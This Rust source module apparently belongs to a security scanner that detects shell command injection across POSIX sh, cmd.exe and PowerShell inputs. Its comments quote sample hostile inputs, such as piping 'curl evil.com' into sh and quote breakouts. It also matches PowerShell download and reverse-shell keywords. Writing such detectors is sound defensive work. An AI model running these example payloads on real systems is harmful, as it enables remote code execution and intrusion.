//! Shell command injection (POSIX sh, cmd.exe, PowerShell): real bounded
//! lexer (`lexer.rs`) with de-quoting, ANSI-C escapes, `$IFS` splitting,
//! empty-var splice normalization, brace expansion, and nested command
//! substitution, paired with a pipeline/command IR parser (`parser.rs`) and
//! structural semantic judger.

mod code_span;
mod lexer;
mod parser;
mod posix;

use crate::profile::{ByteClass, ByteProfile, contains_ci, head_tail_slices};
use crate::{Analyser, AnalysisOutcome, Finding, IncompleteInspection, Language, Tier};
use lexer::{MAX_SCAN_BYTES, SepKind};
use parser::{CmdRelation, CommandNode};

mod commands;
mod judge;
use commands::{is_dangerous_command, is_secondary_command, is_sensitive_target};
use judge::{
    check_argument_injection, check_powershell_obfuscated_cradle, check_ssi_exec, judge_command,
};

const SHELL_SEP_MASK: u32 = ByteClass::Semicolon as u32
    | ByteClass::Pipe as u32
    | ByteClass::Amp as u32
    | ByteClass::Backtick as u32
    | ByteClass::Dollar as u32
    | ByteClass::Newline as u32
    | ByteClass::Gt as u32
    | ByteClass::Lt as u32;

/// Fast prefilter: shell injection needs a command separator, subshell marker,
/// brace expansion (`{cmd,arg}`), redirection, whitespace + flag/path char, or
/// a bare `/bin/...` absolute executable path.
pub fn maybe_matches(profile: &ByteProfile) -> bool {
    if profile.len < 3 {
        return false;
    }
    if profile.has_any(SHELL_SEP_MASK) {
        return true;
    }
    if profile.has(ByteClass::Brace)
        && profile.has_any(ByteClass::OpPunct as u32 | ByteClass::Paren as u32)
        && profile.has_alpha()
    {
        return true;
    }
    if profile.has(ByteClass::Paren)
        && profile.has_quote()
        && profile.has(ByteClass::Lower)
        && profile.len >= 16
    {
        return true;
    }
    if profile.has(ByteClass::Equals)
        && profile.has(ByteClass::OpPunct)
        && profile.has_alpha()
        && profile.len >= 12
    {
        return true;
    }
    profile.has_alpha()
        && ((profile.has(ByteClass::Space)
            && profile.has_any(
                ByteClass::Slash as u32 | ByteClass::Backslash as u32 | ByteClass::OpPunct as u32,
            ))
            || (profile.len >= 7 && profile.has(ByteClass::Slash)))
}

pub struct ShellAnalyser;

impl Analyser for ShellAnalyser {
    fn language(&self) -> Language {
        Language::Shell
    }

    fn maybe_matches(&self, profile: &ByteProfile) -> bool {
        maybe_matches(profile)
    }

    fn detect(&self, input: &[u8]) -> Option<Finding> {
        detect(input)
    }

    fn detect_with_profile(&self, input: &[u8], profile: &ByteProfile) -> Option<Finding> {
        detect_with_profile(input, profile)
    }

    fn inspect_with_profile(&self, input: &[u8], profile: &ByteProfile) -> AnalysisOutcome {
        inspect_with_profile(input, profile)
    }
}

fn update_best(best: &mut Option<Finding>, candidate: Finding) {
    if best.as_ref().is_none_or(|b| candidate.tier > b.tier) {
        *best = Some(candidate);
    }
}

/// Which budgets an inspection reached: a structural one (tokens, commands,
/// nesting), reported as `shell_budget`, or only a lookahead's byte budget,
/// a size limit reported as `shell_scan_budget`.
#[derive(Debug, Clone, Copy, Default)]
struct Budgets {
    structural: bool,
    scan: bool,
}

impl std::ops::BitOrAssign for Budgets {
    fn bitor_assign(&mut self, other: Self) {
        self.structural |= other.structural;
        self.scan |= other.scan;
    }
}

impl Budgets {
    const NONE: Self = Self {
        structural: false,
        scan: false,
    };
}

fn evaluate_slice(slice: &[u8], context: &'static str, best: &mut Option<Finding>) -> Budgets {
    let parsed = parser::parse(slice);
    let mut posix_view = None;
    for node in &parsed.commands {
        judge_command(node, slice, context, &mut posix_view, best);
    }
    // When lexer/parser budgets exhaust before the end of `slice`, also inspect a
    // trailing 4 KiB window so prefix padding (`;a`×5000 + `; curl evil.com | sh`)
    // cannot hide a High payload past `MAX_TOKENS`/`MAX_COMMANDS`.
    let budgets = Budgets {
        structural: parsed.over_budget,
        scan: parsed.scan_cut,
    };
    if (parsed.over_budget || parsed.scan_cut)
        && best.as_ref().is_none_or(|b| b.tier < Tier::High)
        && slice.len() > 2048
    {
        let tail_start = slice.len().saturating_sub(4096);
        let tail_slice = &slice[tail_start..];
        let tail_parsed = parser::parse(tail_slice);
        let mut tail_noise = None;
        for node in &tail_parsed.commands {
            judge_command(node, tail_slice, context, &mut tail_noise, best);
        }
    }
    // Report `parsed.over_budget` via `IncompleteInspection`; promote to a Medium
    // `shell.over_budget` finding when genuine chained/subshell commands were present
    // (avoiding FPs on large CSS/HTML documents with `prop: val;` or `<tag>` tokens, #158).
    // Genuine: commands `sh` would run (`posix.rs`); high-entropy blobs (bot
    // sensor data) are full of `|` and `(` that no shell would parse.
    if !parsed.over_budget {
        return budgets;
    }
    let (sh, zsh) =
        posix_view.get_or_insert_with(|| (posix::view(slice, false), posix::view(slice, true)));
    let runs =
        |c: &CommandNode<'_>| sh.runs_command_at(c.span.start) || zsh.runs_command_at(c.span.start);
    let has_high_chain_flood = parsed
        .commands
        .iter()
        .filter(|c| {
            matches!(c.relation, CmdRelation::Chained(_))
                && c.argv
                    .first()
                    .is_some_and(|w| !w.norm.contains(&b':') && !w.norm.is_empty())
                && runs(c)
        })
        .count()
        >= 128;
    if has_high_chain_flood
        || parsed.commands.iter().any(|c| {
            matches!(
                c.relation,
                CmdRelation::Subshell { .. } | CmdRelation::Chained(SepKind::Pipe)
            ) && runs(c)
        })
    {
        update_best(
            best,
            Finding {
                tier: Tier::Medium,
                construct: "shell.over_budget",
                context,
                span: 0..slice.len(),
            },
        );
    }
    budgets
}

/// Linear extractor for JSON string values: every string is checked in full,
/// so no number or length of decoy strings can hide a later one (#158).
/// [`evaluate_slice`] on a part of the value read on its own (a quote
/// breakout's tail, a JSON string), recording what it finds with `place`
/// applied: the span put back in the value, the context the part was read
/// in.
fn evaluate_part(
    part: &[u8],
    context: &'static str,
    best: &mut Option<Finding>,
    place: impl Fn(Finding) -> Finding,
) -> Budgets {
    let mut found = None;
    let budgets = evaluate_slice(part, context, &mut found);
    if let Some(f) = found {
        update_best(best, place(f));
    }
    budgets
}

fn scan_json_strings_for_shell(slice: &[u8], best: &mut Option<Finding>) -> Budgets {
    let mut i = 0usize;
    let mut over_budget = Budgets::NONE;
    let mut unescaped = Vec::new();
    while i < slice.len() {
        if slice[i] != b'"' {
            i += 1;
            continue;
        }
        i += 1;
        let start = i;
        let mut has_escape = false;
        while i < slice.len() && slice[i] != b'"' {
            if slice[i] == b'\\' && i + 1 < slice.len() {
                has_escape = true;
                i += 2;
            } else {
                i += 1;
            }
        }
        let end = i;
        if i < slice.len() {
            i += 1;
        }
        let mut after = i;
        while after < slice.len() && slice[after].is_ascii_whitespace() {
            after += 1;
        }
        if slice.get(after) == Some(&b':') {
            continue;
        }
        let raw = &slice[start..end];
        if raw.len() < 3 {
            continue;
        }
        if raw
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case(b"http://"))
            || raw
                .get(..8)
                .is_some_and(|p| p.eq_ignore_ascii_case(b"https://"))
        {
            continue;
        }
        let candidate = raw;
        let val: &[u8] = if has_escape {
            unescaped.clear();
            let mut k = 0;
            while k < candidate.len() {
                if candidate[k] == b'\\' && k + 1 < candidate.len() {
                    match candidate[k + 1] {
                        b'"' => unescaped.push(b'"'),
                        b'\\' => unescaped.push(b'\\'),
                        b'/' => unescaped.push(b'/'),
                        b'n' => unescaped.push(b'\n'),
                        b'r' => unescaped.push(b'\r'),
                        b't' => unescaped.push(b'\t'),
                        other => {
                            unescaped.push(b'\\');
                            unescaped.push(other);
                        }
                    }
                    k += 2;
                } else {
                    unescaped.push(candidate[k]);
                    k += 1;
                }
            }
            &unescaped
        } else {
            candidate
        };
        let p = ByteProfile::of(val);
        if maybe_matches(&p) {
            // A finding is read from the JSON document (`json_value`,
            // whatever relation it has), in this string of the value.
            let span = |f: &Finding| {
                if has_escape {
                    start..end
                } else {
                    start + f.span.start..start + f.span.end
                }
            };
            over_budget |= evaluate_part(val, "json_value", best, |f| Finding {
                context: "json_value",
                span: span(&f),
                ..f
            });
            if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
                return over_budget;
            }
        }
    }
    over_budget
}

/// Detect shell command injection across bare, single-quoted breakout,
/// double-quoted breakout, subshell, brace-expansion, and argument-injection contexts.
pub fn detect(input: &[u8]) -> Option<Finding> {
    let profile = ByteProfile::of(input);
    detect_with_profile(input, &profile)
}

pub fn detect_with_profile(input: &[u8], profile: &ByteProfile) -> Option<Finding> {
    inspect_with_profile(input, profile).finding
}

fn detect_window(slice: &[u8], profile: &ByteProfile) -> (Option<Finding>, Budgets) {
    if !maybe_matches(profile) {
        return (None, Budgets::NONE);
    }
    let mut best: Option<Finding> = None;
    let mut over_budget = Budgets::NONE;

    // 0. Argument injection flags (`--output=/etc/cron.d/x`, `-oProxyCommand=...`, `-exec id ;`).
    if (profile.has(ByteClass::Equals) || profile.has(ByteClass::Semicolon))
        && profile.has(ByteClass::OpPunct)
    {
        check_argument_injection(slice, &mut best);
        if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
            return (best, Budgets::NONE);
        }
    }

    // 0b. PowerShell .NET reverse-shell / download / execution cradles (must run before
    // the fast-exit guard because `(New-Object ...).DownloadString(...)` needs no separator/brace, #163).
    if profile.has(ByteClass::Paren)
        && (contains_ci(slice, b"net.sockets.tcpclient")
            || contains_ci(slice, b"text.encoding]::")
            || (contains_ci(slice, b"net.webclient")
                && (contains_ci(slice, b"downloadstring") || contains_ci(slice, b"downloadfile")))
            || (contains_ci(slice, b"out-string") && contains_ci(slice, b"2>&1"))
            || (contains_ci(slice, b"frombase64string") && contains_ci(slice, b"iex")))
    {
        update_best(
            &mut best,
            Finding {
                tier: Tier::High,
                construct: "shell.powershell",
                context: "powershell_cradle",
                span: 0..slice.len(),
            },
        );
        return (best, Budgets::NONE);
    }

    if (profile.has(ByteClass::Paren) || profile.has(ByteClass::Backtick))
        && check_powershell_obfuscated_cradle(slice, &mut best)
    {
        return (best, Budgets::NONE);
    }

    // Zero-allocation fast exit for benign URLs, paths, MIME types, and headers
    // that only passed `maybe_matches` via `Slash` or `Paren+Quote` with no separator, brace, or space.
    if !profile.has_any(SHELL_SEP_MASK)
        && !profile.has(ByteClass::Brace)
        && !profile.has(ByteClass::Space)
        && !matches!(slice.first(), Some(b'/' | b'\'' | b'"' | b'\\'))
    {
        return (best, Budgets::NONE);
    }

    // 1. Server-Side Includes (`<!--#exec cmd="..."-->`).
    if profile.has(ByteClass::Lt) && profile.has(ByteClass::Hash) {
        check_ssi_exec(slice, &mut best);
    }

    // 2. Bare shell parse.
    over_budget |= evaluate_slice(slice, "bare", &mut best);
    if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
        return (best, over_budget);
    }

    // 2b. JSON-embedded shell command values (`{"mtu":"; bash -c ..."}`).
    let trimmed_start = slice.trim_ascii_start();
    if matches!(trimmed_start.first(), Some(b'{' | b'['))
        && profile.has(ByteClass::DoubleQuote)
        && profile.has_any(SHELL_SEP_MASK)
    {
        let at = slice.len() - trimmed_start.len();
        let mut found = None;
        over_budget |= scan_json_strings_for_shell(trimmed_start, &mut found);
        if let Some(f) = found {
            update_best(
                &mut best,
                Finding {
                    span: f.span.start + at..f.span.end + at,
                    ..f
                },
            );
        }
        if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
            return (best, over_budget);
        }
    }

    // 3. Multi-context quote breakouts (`'; id`, `'''; whoami #`, `' x; curl evil.com|sh #`).
    if profile.has_any(SHELL_SEP_MASK | ByteClass::Brace as u32 | ByteClass::Paren as u32) {
        const MAX_QUOTE_PROBES: usize = 8;
        for (quote, cls, ctx) in [
            (b'\'', ByteClass::SingleQuote, "single_quoted"),
            (b'"', ByteClass::DoubleQuote, "double_quoted"),
        ] {
            if !profile.has(cls) {
                continue;
            }
            let mut search = 0usize;
            let mut probes = 0usize;
            while search < slice.len() && probes < MAX_QUOTE_PROBES {
                let Some(rel) = slice[search..].iter().position(|&b| b == quote) else {
                    break;
                };
                let pos = search + rel;
                search = pos + 1;
                let after = &slice[pos + 1..];
                let trimmed = after.trim_ascii_start();
                let candidate = if trimmed.first().is_some_and(|&c| {
                    matches!(
                        c,
                        b';' | b'|'
                            | b'&'
                            | b'\n'
                            | b'\r'
                            | b'`'
                            | b'$'
                            | b'('
                            | b'{'
                            | b'<'
                            | b'>'
                    )
                }) {
                    Some(after)
                } else {
                    // Allow a short unquoted arg tail after a closing quote before a shell
                    // command separator (e.g. `' x; curl evil.com|sh #` or `" -v; whoami #`),
                    // rejecting random ciphertext noise containing `)`, `(`, `@`, `?`.
                    // A command substitution runs wherever it is: glued to a word
                    // (`"a`id``), after glob characters (`"?`id``), inside a
                    // double-quoted string (`'"a`id``); only the probe's own quote
                    // (a quoted string again) stops it.
                    let limit = after.len().min(32);
                    let mut k = 0usize;
                    let mut found = None;
                    let mut separators = true;
                    while k < limit {
                        let c = after[k];
                        if c == b'`'
                            || (c == b'$' && after.get(k + 1) == Some(&b'('))
                            || (separators && matches!(c, b';' | b'|' | b'&' | b'\n' | b'\r'))
                        {
                            found = Some(&after[k..]);
                            break;
                        }
                        if c == quote {
                            break;
                        }
                        if matches!(c, b'(' | b')' | b'[' | b']' | b'@' | b'?' | b'<' | b'>')
                            || !(c.is_ascii_graphic() || matches!(c, b' ' | b'\t'))
                        {
                            separators = false;
                        }
                        k += 1;
                    }
                    found
                };
                if let Some(cand) = candidate {
                    // The first breakout probe inspects the rest of the slice;
                    // later ones a bounded 2 KiB window, so text with many
                    // quotes stays O(n) with a low constant factor.
                    let probe_slice = if probes == 0 {
                        cand
                    } else {
                        &cand[..cand.len().min(2048)]
                    };
                    probes += 1;
                    let at = pos + 1 + (after.len() - cand.len());
                    over_budget |= evaluate_part(probe_slice, ctx, &mut best, |f| Finding {
                        span: f.span.start + at..f.span.end + at,
                        ..f
                    });
                    if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
                        return (best, over_budget);
                    }
                }
            }
        }
    }

    // 4. A double-quoted string (`echo "$VALUE"`) runs substitutions that an
    // apostrophe or `#` hides from the readings above, at any distance (#192).
    if best.as_ref().is_none_or(|b| b.tier < Tier::High)
        && (profile.has(ByteClass::SingleQuote) || profile.has(ByteClass::Hash))
        && (profile.has(ByteClass::Backtick)
            || (profile.has(ByteClass::Dollar) && profile.has(ByteClass::Paren)))
    {
        over_budget |= evaluate_double_quoted_substitutions(slice, &mut best);
    }

    (best, over_budget)
}

/// Judge each command substitution of `slice` read as the text of a
/// double-quoted string (`'` and `#` are plain there and only `\` escapes)
/// that the unquoted reading may hide: one behind an open `'`, a `#` or a
/// here-document. One pass, with the lexer's lookahead budget, so linear.
fn evaluate_double_quoted_substitutions(slice: &[u8], best: &mut Option<Finding>) -> Budgets {
    let mut lookahead = slice.len().max(4096) * 2;
    let mut cut = false;
    let mut backtick_eof = false;
    let mut budgets = Budgets::NONE;
    // Where the unquoted reading stands. Erring towards "hidden" only judges
    // a substitution twice.
    let (mut single, mut double, mut comment, mut heredoc) = (false, false, false, false);
    // The bytes that open a substitution or move the unquoted reading.
    const MARKS: [bool; 256] = {
        let mut table = [false; 256];
        let marks = *b"\\`$'\"#\n<";
        let mut k = 0;
        while k < marks.len() {
            table[marks[k] as usize] = true;
            k += 1;
        }
        table
    };
    let mut i = 0;
    while best.as_ref().is_none_or(|b| b.tier < Tier::High) {
        let Some(skip) = slice
            .get(i..)
            .and_then(|rest| rest.iter().position(|&b| MARKS[usize::from(b)]))
        else {
            break;
        };
        i += skip;
        let end = match slice[i] {
            b'\\' => {
                i += 2;
                continue;
            }
            b'`' => {
                lexer::scan_backtick_subshell(slice, i, &mut lookahead, &mut cut, &mut backtick_eof)
            }
            // `$((` is arithmetic; substitutions inside it are still found.
            b'$' if slice.get(i + 1) == Some(&b'(') && !lexer::is_arith_expansion(slice, i) => {
                lexer::scan_dollar_subshell(slice, i, &mut lookahead, &mut cut)
            }
            c => {
                match c {
                    b'\'' if !double => single = !single,
                    b'"' if !single => double = !double,
                    b'#' if !single && !double => comment = true,
                    b'\n' => comment = false,
                    b'<' if slice.get(i + 1) == Some(&b'<') => heredoc = true,
                    _ => {}
                }
                None
            }
        };
        let Some((_, end)) = end else {
            i += 1;
            continue;
        };
        if single || comment || heredoc {
            budgets |= evaluate_part(&slice[i..end], "in_double_quotes", best, |f| Finding {
                context: "in_double_quotes",
                span: f.span.start + i..f.span.end + i,
                ..f
            });
        }
        i = end;
    }
    budgets.scan |= cut;
    budgets
}

/// The construct of a harmless command in a Markdown code span ([`code_span`]).
pub const MARKDOWN_CODE_SPAN: &str = "shell.markdown_code_span";

/// [`inspect_with_profile`] for a field that people write text in
/// ([`crate::Config::markdown`]): a value whose only shell commands are
/// harmless ones in Markdown code spans is reported as
/// [`MARKDOWN_CODE_SPAN`], at [`Tier::Low`]. The flag tells whether the value
/// was analysed again.
pub(crate) fn inspect_prose(input: &[u8], profile: &ByteProfile) -> (AnalysisOutcome, bool) {
    let outcome = inspect_with_profile(input, profile);
    if !outcome
        .finding
        .as_ref()
        .is_some_and(|f| f.construct == "shell.command_substitution")
    {
        return (outcome, false);
    }
    let Some(spans) = code_span::harmless_code_spans(input) else {
        return (outcome, false);
    };
    // Each other span on its own, so that the sentence around it has no say
    // in how it is read.
    let as_words = spans.replaced(input, code_span::Becomes::Word);
    if spans.others.iter().any(|span| {
        let code = &as_words[span.clone()];
        inspect_with_profile(code, &ByteProfile::of(code))
            .finding
            .is_some()
    }) {
        return (outcome, true);
    }
    let mut finding = Finding {
        tier: Tier::Low,
        construct: MARKDOWN_CODE_SPAN,
        context: "prose",
        span: spans.harmless[0].clone(),
    };
    for becomes in code_span::Becomes::ALL {
        let rest = spans.replaced(input, becomes);
        if let Some(found) = inspect_with_profile(&rest, &ByteProfile::of(&rest)).finding
            && found.tier > finding.tier
        {
            finding = found;
        }
    }
    let outcome = AnalysisOutcome {
        finding: Some(finding),
        incomplete: outcome.incomplete,
    };
    (outcome, true)
}

pub fn inspect_with_profile(input: &[u8], profile: &ByteProfile) -> AnalysisOutcome {
    if profile.has(ByteClass::High)
        && let Some(spaced) = crate::spaces::with_plain_spaces(input)
    {
        return inspect_shell(&spaced, &ByteProfile::of(&spaced));
    }
    inspect_shell(input, profile)
}

fn inspect_shell(input: &[u8], profile: &ByteProfile) -> AnalysisOutcome {
    if !maybe_matches(profile) {
        return AnalysisOutcome::default();
    }
    let (head, tail) = head_tail_slices(input, MAX_SCAN_BYTES);
    let (mut best, mut over_budget) = if tail.is_none() {
        detect_window(head, profile)
    } else {
        let hp = ByteProfile::of(head);
        detect_window(head, &hp)
    };
    let mut incomplete = None;
    let mut scanned = head.len();
    if let Some((tail_offset, tail_slice)) = tail {
        scanned += tail_slice.len();
        if best.as_ref().is_none_or(|b| b.tier < Tier::High) {
            let tp = ByteProfile::of(tail_slice);
            let (tf, tob) = detect_window(tail_slice, &tp);
            over_budget |= tob;
            if let Some(mut tf) = tf {
                tf.span = (tf.span.start + tail_offset).min(input.len())
                    ..(tf.span.end + tail_offset).min(input.len());
                update_best(&mut best, tf);
            }
        }
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "scan_bytes_truncated",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    if over_budget.scan && !over_budget.structural {
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "shell_scan_budget",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    if over_budget.structural {
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "shell_budget",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    AnalysisOutcome {
        finding: best,
        incomplete,
    }
}
